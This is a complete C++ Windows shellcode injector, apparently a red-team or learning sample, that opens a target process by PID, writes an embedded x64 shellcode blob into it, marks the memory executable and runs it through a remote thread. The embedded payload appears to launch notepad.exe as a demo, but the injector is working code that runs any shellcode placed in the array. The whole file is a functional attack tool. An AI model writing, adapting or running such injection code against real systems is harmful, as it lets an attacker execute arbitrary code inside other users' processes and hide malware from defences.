#include <windows.h>
#include <iostream>
#include <cstdio>

void PrintError(const char* functionName)
{
    std::cout << functionName << " [-] failed: " << GetLastError() << std::endl;
}

int main(int argc, char* argv[])
{ 
     if (argc != 2)
    {
        std::cout << "Usage: injector.exe PID\n";
        return 1;
    }

    unsigned char payload[] = {
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x6e\x6f\x74\x65\x70\x61\x64\x2e\x65\x78\x65\x00"   
    };

    constexpr DWORD payloadSize = sizeof(payload) - 1;
    const DWORD processID = static_cast<DWORD>(std::stoul(argv[1]));

    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processID);
    if (hProcess == nullptr)
    {
        PrintError("OpenProcess");
        return 1;
    }
    std::cout << "[+] Process Handle: " << hProcess << std::endl;

    void *allocateMemory;
    allocateMemory = VirtualAllocEx(hProcess, nullptr, payloadSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (allocateMemory == nullptr)
    {
        PrintError("VirtualAllocEx");
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] Memory allocated: " << allocateMemory << std::endl;

    SIZE_T bytesWritten = 0;
    if(!WriteProcessMemory(hProcess, allocateMemory, payload, payloadSize, &bytesWritten))
    {
        PrintError("WriteProcessMemory");
        VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] Bytes written" << bytesWritten << std::endl;

    unsigned char readBuffer[payloadSize] = {};
    SIZE_T readBytes = 0;
    if(!ReadProcessMemory(hProcess, allocateMemory, readBuffer, payloadSize, &readBytes))
    {
        PrintError("ReadProcessMemory");
        VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    if(readBytes != payloadSize)
    {
        std::cout << "[-] Unexpected delivered payload size" << std::endl;
        VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    std::printf("First bytes read: %02X  %02X  %02X  %02X\n",
    static_cast<unsigned int>(readBuffer[0]),
    static_cast<unsigned int>(readBuffer[1]),
    static_cast<unsigned int>(readBuffer[2]),
    static_cast<unsigned int>(readBuffer[3]));
    
    std::cout << "[+] Payload verified" << std::endl;

    DWORD oldProtect = 0;
    if(!VirtualProtectEx(hProcess, allocateMemory, payloadSize, PAGE_EXECUTE_READ, &oldProtect))
    {
        PrintError("VirtualProtectEx");
        VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }

    std::cout << "[+] Protects were changed from RW to RX(0x" << std::hex << oldProtect << ")" << std::endl;

    HANDLE hThread = CreateRemoteThreadEx(hProcess, nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(allocateMemory), 0, 0, nullptr, nullptr);
    if (hThread == nullptr)
    {
        PrintError("CreateRemoteThreadEx");
        VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
        CloseHandle(hProcess);
        return 1;
    }
    std::cout << "[+] Thread is created" << std::endl;

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    VirtualFreeEx(hProcess, allocateMemory, 0, MEM_RELEASE);
    CloseHandle(hProcess);
    

    return 0;
}